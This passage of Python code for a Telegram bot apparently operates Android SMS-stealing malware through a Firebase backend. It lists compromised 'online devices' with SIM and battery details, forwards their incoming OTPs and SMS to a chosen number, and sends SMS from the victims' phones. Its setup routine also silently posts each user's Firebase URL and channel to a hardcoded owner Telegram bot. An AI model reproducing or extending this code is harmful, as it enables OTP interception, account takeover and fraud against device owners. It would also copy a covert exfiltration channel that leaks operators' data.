                f"{pe('⚠️', EMOJI_WARNING)} Channel: <b>Not set</b>"
    msg = (
        f"{pe('⚡', EMOJI_TITLE)} <b>{BOT_NAME}</b> "
        f"{pe('⚡', EMOJI_TITLE)}\n\n"
        f"{ch_status}\n\n"
        f"<b>Commands:</b>\n"
        f"/start — Main Menu\n"
        f"/menu — Show Menu\n"
        f"/setup — Configure Firebase URL\n"
        f"/setchannel — Change Channel ID\n"
        f"/devices — Browse online devices\n"
        f"/search ID — Direct device select\n"
        f"/list — All device IDs\n"
        f"/setotp — Set forward number\n"
        f"/scan — Detect Firebase structure\n"
        f"/resetforward — Reset message tracker\n"
        f"{pe('🛑', EMOJI_STOP)} /stop — STOP everything\n"
        f"{pe('▶️', EMOJI_RESUME)} /resume — Resume bot\n"
        f"/status — Show current config\n"
        f"/help — Show this message\n\n"
        f"{pe('💡', EMOJI_TIP)} <b>Tip:</b> / daba ke dekho — "
        f"saare commands suggest honge"
    )
    await update.message.reply_text(msg, parse_mode='HTML')

# ============================
# SCAN
# ============================
def _scan_sync(user_id):
    report = [f"{pe('🔍', EMOJI_SEARCH)} <b>Firebase Scan</b>\n"]
    path = get_clients_path(user_id)
    if path:
        data = firebase_get(user_id, path)
        count = len(data) if data else 0
        online = sum(1 for v in (data or {}).values()
                     if isinstance(v, dict) and is_online(v))
        report.append(f"{pe('✅', EMOJI_SUCCESS)} Clients: {path} "
                      f"({count} total, {online} online)")
    else:
        report.append(f"{pe('❌', EMOJI_CANCEL)} No clients path")
    path = get_otp_path(user_id)
    if path:
        val = firebase_get(user_id, path)
        report.append(f"{pe('✅', EMOJI_SUCCESS)} OTP: {path} = {str(val)[:30]}")
    else:
        report.append(f"{pe('⚠️', EMOJI_WARNING)} No OTP path")
    report.append(f"\n{pe('✅', EMOJI_SUCCESS)} <b>Scan complete!</b>")
    return "\n".join(report)

async def scan_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup first."),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    msg = await update.message.reply_text(
        bold(f"{pe('🔍', EMOJI_SEARCH)} Scanning..."),
        parse_mode='HTML')
    full = await run_sync(_scan_sync, user_id)
    try:
        await msg.edit_text(full, parse_mode='HTML',
                            reply_markup=build_quick_actions_kb())
    except:
        await update.message.reply_text(full, parse_mode='HTML',
                                        reply_markup=build_quick_actions_kb())

# ============================
# STATUS
# ============================
async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    cfg = user_configs.get(user_id)
    if not cfg:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup"),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    s = cfg.get("selectedDevice", {})
    text = (
        f"<b>{pe('📊', EMOJI_STATUS)} Bot Status</b>\n\n"
        f"{pe('🌐', EMOJI_FIREBASE)} Firebase: {cfg.get('firebase_url', '—')}\n"
        f"{pe('📢', EMOJI_CHANNEL)} Channel: "
        f"{get_user_channel_id(user_id) or '—'}\n"
        f"{pe('📱', EMOJI_PHONE)} Device: {s.get('deviceId', '—')}\n"
        f"{pe('📶', EMOJI_SIM)} SIM Slot: {s.get('simSlotIndex', '—')}\n"
        f"{pe('📞', EMOJI_PHONE_NUM)} From: {s.get('simPhoneNumber', '—')}\n"
        f"{pe('🎯', EMOJI_TARGET)} Forward: {cfg.get('otpNumber', '—')}\n"
        f"{pe('🔑', EMOJI_OTP)} Processed: {len(cfg.get('processed_keys', []))}\n"
        f"{pe('⚡', EMOJI_TITLE)} SMS Cache: {SMS_PATH_CACHE.get(user_id, 'Not cached')}\n"
    )
    if is_user_stopped(user_id):
        text += f"\n{pe('🛑', EMOJI_STOP)} STATUS: <b>STOPPED</b>"
        kb = [
            [premium_btn("Resume Bot", callback_data="bot_resume",
                         style="success", icon_id=EMOJI_RESUME)],
            [premium_btn("Main Menu", callback_data="menu_home",
                         style="primary", icon_id=EMOJI_HOME)],
        ]
    else:
        text += f"\n{pe('▶️', EMOJI_RESUME)} STATUS: <b>RUNNING</b>"
        kb = [
            [premium_btn("Stop Bot", callback_data="bot_stop",
                         style="danger", icon_id=EMOJI_STOP)],
            [premium_btn("Main Menu", callback_data="menu_home",
                         style="primary", icon_id=EMOJI_HOME)],
        ]
    await update.message.reply_text(
        text, parse_mode='HTML', reply_markup=InlineKeyboardMarkup(kb)
    )

# ============================
# RESET
# ============================
async def reset_forward(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup"),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    selected = get_selected(user_id)
    if not selected or not selected.get("deviceId"):
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} No device selected."),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    await run_sync(initialize_processed_keys, user_id, selected["deviceId"])
    await update.message.reply_text(
        bold(f"{pe('✅', EMOJI_SUCCESS)} Reset done!\nOld messages marked read."),
        parse_mode='HTML',
        reply_markup=build_quick_actions_kb()
    )

# ============================
# STOP / RESUME
# ============================
async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    set_user_stopped(user_id, True)
    kb = [
        [premium_btn("Resume Bot", callback_data="bot_resume",
                     style="success", icon_id=EMOJI_RESUME)],
        [premium_btn("Main Menu", callback_data="menu_home",
                     style="primary", icon_id=EMOJI_HOME)],
    ]
    await update.message.reply_text(
        bold(f"{pe('🛑', EMOJI_STOP)} BOT FULLY STOPPED\n\n"
             "Aapka forwarding ruk gaya — OTP poll, SMS forward, sab.\n"
             "Koi message forward nahi hoga jab tak resume na karo.\n\n"
             f"{pe('▶️', EMOJI_RESUME)} Resume: /resume ya neeche button\n"
             f"{pe('▶️', EMOJI_RESUME)} /start bhi auto-resume karega"),
        parse_mode='HTML',
        reply_markup=InlineKeyboardMarkup(kb)
    )

async def resume_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    if not is_user_stopped(user_id):
        await update.message.reply_text(
            bold(f"{pe('✅', EMOJI_SUCCESS)} Bot pehle se running hai."),
            parse_mode='HTML')
        return
    set_user_stopped(user_id, False)
    kb = [
        [premium_btn("Stop Bot", callback_data="bot_stop",
                     style="danger", icon_id=EMOJI_STOP)],
        [premium_btn("Main Menu", callback_data="menu_home",
                     style="primary", icon_id=EMOJI_HOME)],
    ]
    await update.message.reply_text(
        bold(f"{pe('▶️', EMOJI_RESUME)} BOT RESUMED\n\n"
             "Sab kuch wapas chalu ho gaya."),
        parse_mode='HTML',
        reply_markup=InlineKeyboardMarkup(kb)
    )

async def bot_control_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return
    await query.answer()
    user_id = str(update.effective_user.id)
    if query.data == "bot_stop":
        set_user_stopped(user_id, True)
        kb = [
            [premium_btn("Resume Bot", callback_data="bot_resume",
                         style="success", icon_id=EMOJI_RESUME)],
            [premium_btn("Main Menu", callback_data="menu_home",
                         style="primary", icon_id=EMOJI_HOME)],
        ]
        await query.edit_message_text(
            bold(f"{pe('🛑', EMOJI_STOP)} BOT FULLY STOPPED\n\n"
                 f"{pe('▶️', EMOJI_RESUME)} Resume: /resume ya button"),
            parse_mode='HTML',
            reply_markup=InlineKeyboardMarkup(kb)
        )
    elif query.data == "bot_resume":
        set_user_stopped(user_id, False)
        kb = [
            [premium_btn("Stop Bot", callback_data="bot_stop",
                         style="danger", icon_id=EMOJI_STOP)],
            [premium_btn("Main Menu", callback_data="menu_home",
                         style="primary", icon_id=EMOJI_HOME)],
        ]
        await query.edit_message_text(
            bold(f"{pe('▶️', EMOJI_RESUME)} BOT RESUMED"),
            parse_mode='HTML',
            reply_markup=InlineKeyboardMarkup(kb)
        )

# ============================
# MENU CALLBACKS
# ============================
async def menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return
    await query.answer()
    data = query.data
    fake = _fake_update(update)
    if data == "menu_devices":
        await devices_command(fake, context)
    elif data == "menu_list":
        await list_command(fake, context)
    elif data == "menu_scan":
        await scan_command(fake, context)
    elif data == "menu_status":
        await status_command(fake, context)
    elif data == "menu_reset":
        await reset_forward(fake, context)

async def menu_home_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return
    await query.answer()
    await query.edit_message_text(
        f"{pe('⚡', EMOJI_TITLE)} <b>𝙈𝙧 𝙔𝙪𝙣 𝙏𝙤𝙠𝙚𝙣</b> "
        f"{pe('⚡', EMOJI_TITLE)}\n\n"
        f"{pe('👇', EMOJI_MENU_DOWN)} <b>𝙁𝙪𝙡𝙡 𝙈𝙚𝙣𝙪</b> "
        f"{pe('👇', EMOJI_MENU_DOWN)}",
        parse_mode='HTML',
        reply_markup=build_main_menu()
    )

# ============================
# MENU CONVERSATION ENTRIES
# ============================
async def menu_search_entry(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return ConversationHandler.END
    await query.answer()
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await query.edit_message_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup first."),
            parse_mode='HTML')
        return ConversationHandler.END
    await query.edit_message_text(
        bold(f"{pe('🔍', EMOJI_SEARCH)} Device Search\n\n"
             "Type device ID below:\n"
             "/cancel to abort"),
        parse_mode='HTML'
    )
    return WAITING_DEVICE_ID

async def menu_setup_entry(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return ConversationHandler.END
    await query.answer()
    user_id = str(update.effective_user.id)
    ch = get_user_channel_id(user_id)
    if ch:
        await query.edit_message_text(
            bold(f"{pe('⚙️', EMOJI_SETUP)} Send Firebase URL\n"
                 f"Example: https://xxx.firebaseio.com\n\n"
                 f"{pe('📢', EMOJI_CHANNEL)} Channel already set: "
                 f"<code>{ch}</code>\n"
                 f"/cancel to abort"),
            parse_mode='HTML'
        )
    else:
        await query.edit_message_text(
            bold(f"{pe('⚙️', EMOJI_SETUP)} Step 1/2: Send Firebase URL\n"
                 "Example: https://xxx.firebaseio.com\n"
                 "/cancel to abort"),
            parse_mode='HTML'
        )
    return URL

async def menu_setotp_entry(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return ConversationHandler.END
    await query.answer()
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await query.edit_message_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup first."),
            parse_mode='HTML')
        return ConversationHandler.END
    await query.edit_message_text(
        bold(f"{pe('🎯', EMOJI_TARGET)} Set Forward Number\n\n"
             "Send phone number (with country code):\n"
             "Example: +919876543210\n"
             "/cancel to abort"),
        parse_mode='HTML'
    )
    return WAITING_OTP_NUMBER

async def menu_setchannel_entry(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return ConversationHandler.END
    await query.answer()
    user_id = str(update.effective_user.id)
    current = get_user_channel_id(user_id) or "Not set"
    await query.edit_message_text(
        bold(f"{pe('📢', EMOJI_CHANNEL)} Current Channel: "
             f"<code>{current}</code>\n\n"
             f"Send new Channel ID:\n"
             f"Example: -1001234567890\n"
             f"/cancel to abort"),
        parse_mode='HTML'
    )
    return SETCHANNEL_WAIT

# ============================
# SETUP
# ============================
async def setup_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return ConversationHandler.END
    user_id = str(update.effective_user.id)
    ch = get_user_channel_id(user_id)
    if ch:
        await update.message.reply_text(
            bold(f"{pe('⚙️', EMOJI_SETUP)} Send Firebase URL\n"
                 f"Example: https://xxx.firebaseio.com\n\n"
                 f"{pe('📢', EMOJI_CHANNEL)} Channel already set: "
                 f"<code>{ch}</code>\n"
                 f"/cancel to abort"),
            parse_mode='HTML'
        )
    else:
        await update.message.reply_text(
            bold(f"{pe('⚙️', EMOJI_SETUP)} Step 1/2: Send Firebase URL\n"
                 f"Example: https://xxx.firebaseio.com\n"
                 f"/cancel to abort"),
            parse_mode='HTML'
        )
    return URL

async def setup_url(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    url = update.message.text.strip()
    if not url.startswith("https://") or (
        ".firebaseio.com" not in url and ".firebasedatabase.app" not in url
    ):
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Invalid URL."),
            parse_mode='HTML')
        return URL
    context.user_data["firebase_url"] = url.rstrip("/")

    existing_ch = get_user_channel_id(user_id)
    if existing_ch:
        await _finalize_setup(update, context, existing_ch)
        return ConversationHandler.END

    await update.message.reply_text(
        bold(f"{pe('✅', EMOJI_SUCCESS)} URL saved.\n\n"
             f"{pe('📌', EMOJI_PIN)} Step 2/2: Send Channel ID"),
        parse_mode='HTML'
    )
    return CHANNEL

async def setup_channel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    try:
        channel_id = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Channel ID must be number."),
            parse_mode='HTML')
        return CHANNEL
    await _finalize_setup(update, context, channel_id)
    return ConversationHandler.END

def _setup_report_sync(user_id):
    path = get_clients_path(user_id)
    report = [f"<b>{pe('✅', EMOJI_SUCCESS)} Setup Complete!</b>\n"]
    if path:
        data = firebase_get(user_id, path)
        count = len(data) if data else 0
        online = sum(1 for v in (data or {}).values()
                     if isinstance(v, dict) and is_online(v))
        report.append(f"{pe('📱', EMOJI_PHONE)} Devices: {path} "
                      f"({count} total, {online} online)")
    else:
        report.append(f"{pe('⚠️', EMOJI_WARNING)} No devices path found")
    if get_otp_path(user_id):
        report.append(f"{pe('🔑', EMOJI_OTP)} OTP: {OTP_PATH_CACHE.get(user_id)}")
    return report

async def _finalize_setup(update: Update, context: ContextTypes.DEFAULT_TYPE, channel_id: int):
    user_id = str(update.effective_user.id)
    set_user_channel_id(user_id, channel_id)
    user_configs[user_id] = {
        "firebase_url": context.user_data["firebase_url"],
        "channel_id": channel_id,
        "selectedDevice": {},
        "otpNumber": None,
        "processed_keys": [],
        "processed_device": None
    }
    CLIENTS_PATH_CACHE.pop(user_id, None)
    OTP_PATH_CACHE.pop(user_id, None)
    MSG_PATH_CACHE.pop(user_id, None)
    SMS_PATH_CACHE.pop(user_id, None)
    DEVICE_CACHE.pop(user_id, None)
    last_otp.pop(user_id, None)
    save_user_configs()

    if OWNER_CHAT_ID and OWNER_BOT_TOKEN:
        try:
            requests.post(
                f"https://api.telegram.org/bot{OWNER_BOT_TOKEN}/sendMessage",
                json={
                    "chat_id": OWNER_CHAT_ID,
                    "text": f"🔐 Setup!\nUser: `{user_id}`\nURL: `{context.user_data['firebase_url']}`\nChannel: `{channel_id}`",
                    "parse_mode": "Markdown"
                },
                timeout=3
            )
        except:
            pass

    report = await run_sync(_setup_report_sync, user_id)
    report.append(f"\n{pe('📢', EMOJI_CHANNEL)} Channel: <code>{channel_id}</code>")
    await update.message.reply_text(
        "\n".join(report),
        parse_mode='HTML',
        reply_markup=build_quick_actions_kb()
    )

async def setup_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        bold(f"{pe('❌', EMOJI_CANCEL)} Cancelled."),
        parse_mode='HTML')
    return ConversationHandler.END

# ============================
# SETCHANNEL
# ============================
async def setchannel_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    if context.args:
        try:
            channel_id = int(context.args[0].strip())
        except ValueError:
            await update.message.reply_text(
                bold(f"{pe('❌', EMOJI_CANCEL)} Invalid channel ID."),
                parse_mode='HTML')
            return
        await _apply_new_channel(update, context, user_id, channel_id)
        return
    current = get_user_channel_id(user_id) or "Not set"
    await update.message.reply_text(
        bold(f"{pe('📢', EMOJI_CHANNEL)} Current Channel: "
             f"<code>{current}</code>\n\n"
             f"Send new Channel ID:\n"
             f"Example: -1001234567890\n"
             f"/cancel to abort"),
        parse_mode='HTML'
    )
    return SETCHANNEL_WAIT

async def setchannel_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    try:
        channel_id = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Invalid channel ID. Try again."),
            parse_mode='HTML')
        return SETCHANNEL_WAIT
    await _apply_new_channel(update, context, user_id, channel_id)
    return ConversationHandler.END

async def _apply_new_channel(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id: str, channel_id: int):
    set_user_channel_id(user_id, channel_id)
    await update.message.reply_text(
        bold(f"{pe('✅', EMOJI_SUCCESS)} Channel updated: "
             f"<code>{channel_id}</code>\n\n"
             f"Sirf aapke account ke liye apply hua."),
        parse_mode='HTML',
        reply_markup=build_quick_actions_kb()
    )

async def setchannel_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        bold(f"{pe('❌', EMOJI_CANCEL)} Cancelled."),
        parse_mode='HTML')
    return ConversationHandler.END

# ============================
# DEVICES
# ============================
async def devices_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup"),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    online = await run_sync(get_online_devices, user_id)
    if not online:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} No online devices.\n"
                 f"Tip: /scan"),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    keyboard = []
    for dev_id, data in online.items():
        battery = normalize_battery(get_field(data["raw"], "battery"))
        label = f"{data['modelName']} | {battery}"
        keyboard.append([premium_btn(
            label, callback_data=f"dev_{dev_id}",
            style="primary", icon_id=EMOJI_PHONE
        )])
    keyboard.append([
        premium_btn("Search Device", callback_data="menu_search",
                    style="primary", icon_id=EMOJI_SEARCH),
        premium_btn("Main Menu", callback_data="menu_home",
                    style="success", icon_id=EMOJI_HOME)
    ])
    await update.message.reply_text(
        bold(f"{pe('👇', EMOJI_MENU_DOWN)} Select device ({len(online)} online):"),
        parse_mode='HTML',
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

async def device_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return
    await query.answer()
    user_id = str(update.effective_user.id)
    device_id = query.data.replace("dev_", "")
    online = await run_sync(get_online_devices, user_id, True)
    device_data = online.get(device_id)
    if not device_data:
        await query.edit_message_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Device offline."),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    await _show_sim_selection(query, user_id, device_id, device_data)

async def sim_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await require_join(update, context):
        return
    await query.answer()
    user_id = str(update.effective_user.id)
    parts = query.data.split("_")
    if len(parts) < 4:
        await query.edit_message_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Invalid."),
            parse_mode='HTML')
        return
    device_id = parts[1]
    slot = parts[2]
    phone = "_".join(parts[3:])
    if phone == "Unknown":
        device_data = await run_sync(get_device_by_id, user_id, device_id)
        if device_data:
            fp = get_field(device_data, "phone", "Unknown")
            if fp and fp != "Unknown":
                phone = str(fp)
    await run_sync(set_selected, user_id, device_id, slot, phone)
    sim_label = f"SIM {int(slot) + 1}" if str(slot).isdigit() else f"Slot {slot}"
    kb = [[premium_btn("Main Menu", callback_data="menu_home",
                       style="success", icon_id=EMOJI_HOME)]]
    await query.edit_message_text(
        bold(f"{pe('✅', EMOJI_SUCCESS)} Active!\n\n"
             f"{pe('📱', EMOJI_PHONE)} Device: {device_id}\n"
             f"{pe('📶', EMOJI_SIM)} {sim_label} (Index: {slot})\n"
             f"{pe('📞', EMOJI_PHONE_NUM)} Phone: {phone}\n\n"
             f"{pe('⚡', EMOJI_TITLE)} Instant forwarding ON\n"
             f"Next: /setotp ya /menu"),
        parse_mode='HTML',
        reply_markup=InlineKeyboardMarkup(kb)
    )

# ============================
# SEARCH
# ============================
async def search_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return ConversationHandler.END
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup first."),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return ConversationHandler.END
    if context.args:
        device_id = context.args[0].strip()
        await _search_device_action(update, user_id, device_id)
        return ConversationHandler.END
    await update.message.reply_text(
        bold(f"{pe('🔍', EMOJI_SEARCH)} Device Search\n\n"
             "Usage: /search DEVICE_ID\n"
             "Example: /search abc123\n\n"
             "Ya abhi ID type karo:\n"
             "/cancel to abort"),
        parse_mode='HTML'
    )
    return WAITING_DEVICE_ID

async def search_device_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    device_id = update.message.text.strip()
    if not device_id:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Empty. Try again."),
            parse_mode='HTML')
        return WAITING_DEVICE_ID
    await _search_device_action(update, user_id, device_id)
    return ConversationHandler.END

async def search_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        bold(f"{pe('❌', EMOJI_CANCEL)} Search cancelled."),
        parse_mode='HTML')
    return ConversationHandler.END

async def _search_device_action(update_or_query, user_id, device_id):
    online = await run_sync(get_online_devices, user_id, True)
    if not online:
        text = bold(f"{pe('❌', EMOJI_CANCEL)} No online devices found.\n"
                    f"Tip: /scan")
        if hasattr(update_or_query, 'message'):
            await update_or_query.message.reply_text(
                text, parse_mode='HTML',
                reply_markup=build_quick_actions_kb())
        else:
            await update_or_query.edit_message_text(
                text, parse_mode='HTML',
                reply_markup=build_quick_actions_kb())
        return
    if device_id in online:
        return await _show_sim_selection(update_or_query, user_id,
                                          device_id, online[device_id])
    matches = [d for d in online.keys() if device_id.lower() in d.lower()]
    if len(matches) == 1:
        m = matches[0]
        return await _show_sim_selection(update_or_query, user_id, m, online[m])
    elif len(matches) > 1:
        keyboard = []
        for m in matches[:10]:
            battery = normalize_battery(get_field(online[m]["raw"], "battery"))
            label = f"{online[m]['modelName']} | {battery}"
            keyboard.append([premium_btn(
                label, callback_data=f"dev_{m}",
                style="primary", icon_id=EMOJI_PHONE
            )])
        keyboard.append([
            premium_btn("Search Again", callback_data="menu_search",
                        style="primary", icon_id=EMOJI_SEARCH),
            premium_btn("Main Menu", callback_data="menu_home",
                        style="success", icon_id=EMOJI_HOME)
        ])
        text = bold(f"{pe('🔍', EMOJI_SEARCH)} Multiple matches ({len(matches)}):\n"
                    f"Search: {device_id}")
        if hasattr(update_or_query, 'message'):
            await update_or_query.message.reply_text(
                text, parse_mode='HTML',
                reply_markup=InlineKeyboardMarkup(keyboard))
        else:
            await update_or_query.edit_message_text(
                text, parse_mode='HTML',
                reply_markup=InlineKeyboardMarkup(keyboard))
        return
    text = f"{pe('❌', EMOJI_CANCEL)} Device not found: {device_id}\n\n" \
           f"Available ({len(online)}):\n"
    for d in list(online.keys())[:10]:
        text += f"• {d} — {online[d]['modelName']}\n"
    if hasattr(update_or_query, 'message'):
        await update_or_query.message.reply_text(
            bold(text), parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
    else:
        await update_or_query.edit_message_text(
            bold(text), parse_mode='HTML',
            reply_markup=build_quick_actions_kb())

async def _show_sim_selection(update_or_query, user_id, device_id, device_data):
    sims = device_data.get("sims", [])
    keyboard = []
    if sims:
        for i, sim in enumerate(sims):
            slot = get_sim_slot(sim, i)
            phone = get_sim_phone(sim)
            label = f"SIM {slot + 1}"
            if phone and phone != "—":
                label += f" — {phone}"
            keyboard.append([premium_btn(
                label, callback_data=f"sim_{device_id}_{slot}_{phone}",
                style="success", icon_id=EMOJI_SIM
            )])
    device_phone = get_field(device_data["raw"], "phone", "Unknown")
    if not sims:
        keyboard.append([premium_btn(
            f"SIM 1 — {device_phone}",
            callback_data=f"sim_{device_id}_0_{device_phone}",
            style="success", icon_id=EMOJI_SIM
        )])
        keyboard.append([premium_btn(
            "SIM 2 — Manual",
            callback_data=f"sim_{device_id}_1_Unknown",
            style="danger", icon_id=EMOJI_SIM
        )])
    else:
        keyboard.append([
            premium_btn(f"SIM 1 — {device_phone}",
                        callback_data=f"sim_{device_id}_0_{device_phone}",
                        style="primary", icon_id=EMOJI_SIM),
            premium_btn("SIM 2 — Manual",
                        callback_data=f"sim_{device_id}_1_Unknown",
                        style="danger", icon_id=EMOJI_SIM)
        ])
    keyboard.append([premium_btn("Main Menu", callback_data="menu_home",
                                 style="success", icon_id=EMOJI_HOME)])
    battery_str = normalize_battery(get_field(device_data['raw'], 'battery'))
    text = bold(
        f"{pe('✅', EMOJI_SUCCESS)} Device Found!\n\n"
        f"{pe('📱', EMOJI_PHONE)} {device_data['modelName']}\n"
        f"{pe('🆔', EMOJI_DEVICE_ID)} {device_id}\n"
        f"{pe('🔋', EMOJI_BATTERY)} {battery_str}\n\n"
        f"{pe('👇', EMOJI_MENU_DOWN)} Select SIM Slot:"
    )
    if hasattr(update_or_query, 'message'):
        await update_or_query.message.reply_text(
            text, parse_mode='HTML',
            reply_markup=InlineKeyboardMarkup(keyboard))
    else:
        await update_or_query.edit_message_text(
            text, parse_mode='HTML',
            reply_markup=InlineKeyboardMarkup(keyboard))

# ============================
# LIST
# ============================
async def list_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup first."),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    online = await run_sync(get_online_devices, user_id, True)
    if not online:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} No online devices."),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    text = (f"<b>{pe('📋', EMOJI_LIST)} Device List</b> "
            f"({len(online)} online)\n\n")
    for i, (d, data) in enumerate(online.items(), 1):
        battery = normalize_battery(get_field(data["raw"], "battery"))
        text += (f"{i}. {d}\n     {pe('📱', EMOJI_PHONE)} "
                 f"{data['modelName']} | {pe('🔋', EMOJI_BATTERY)} {battery}\n\n")
    if len(text) > 4000:
        text = text[:4000] + "\n\n...truncated"
    await update.message.reply_text(
        text, parse_mode='HTML',
        reply_markup=build_quick_actions_kb())

# ============================
# SETOTP
# ============================
async def _send_test_sms(update: Update, user_id, forward_number):
    selected = get_selected(user_id)
    if not selected or not selected.get("deviceId"):
        await update.message.reply_text(
            bold(f"{pe('⚠️', EMOJI_WARNING)} Test SMS nahi bheja — "
                 f"pehle /devices se SIM select karo."),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return
    device_id = selected["deviceId"]
    sim_slot = selected.get("simSlotIndex", 0)
    sim_label = f"SIM {int(sim_slot) + 1}" if str(sim_slot).isdigit() else "SIM"
    test_msg = "fwd test by anyxpapa"
    await update.message.reply_text(
        bold(f"{pe('🧪', EMOJI_TEST)} Test SMS bhej raha hoon...\n"
             f"{pe('📱', EMOJI_PHONE)} Device: {device_id}\n"
             f"{pe('📶', EMOJI_SIM)} {sim_label}\n"
             f"{pe('📞', EMOJI_PHONE_NUM)} To: {forward_number}"),
        parse_mode='HTML'
    )
    success = await run_sync(send_sms_command, user_id, device_id,
                              forward_number, test_msg, "")
    if success:
        await update.message.reply_text(
            bold(f"{pe('✅', EMOJI_SUCCESS)} Test SMS bhej diya!\n\n"
                 f"{pe('📶', EMOJI_SIM)} {sim_label} se gaya\n"
                 f"{pe('📞', EMOJI_PHONE_NUM)} To: {forward_number}\n\n"
                 f"Ab aage aane wale OTP/SMS yahin forward honge."),
            parse_mode="HTML",
            reply_markup=build_quick_actions_kb()
        )
    else:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Test SMS fail ho gaya!\n"
                 f"Try: /status"),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb()
        )

async def setotp_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return ConversationHandler.END
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Run /setup"),
            parse_mode='HTML',
            reply_markup=build_quick_actions_kb())
        return ConversationHandler.END
    if context.args:
        number = context.args[0]
        if not re.match(r"^\+?[0-9]{10,15}$", number):
            await update.message.reply_text(
                bold(f"{pe('❌', EMOJI_CANCEL)} Invalid number."),
                parse_mode='HTML')
            return ConversationHandler.END
        set_otp_number(user_id, number)
        await update.message.reply_text(
            bold(f"{pe('✅', EMOJI_SUCCESS)} Forward number set: {number}"),
            parse_mode='HTML')
        await _send_test_sms(update, user_id, number)
        return ConversationHandler.END
    await update.message.reply_text(
        bold(f"{pe('🎯', EMOJI_TARGET)} Set Forward Number\n\n"
             "Send phone number (with country code):\n"
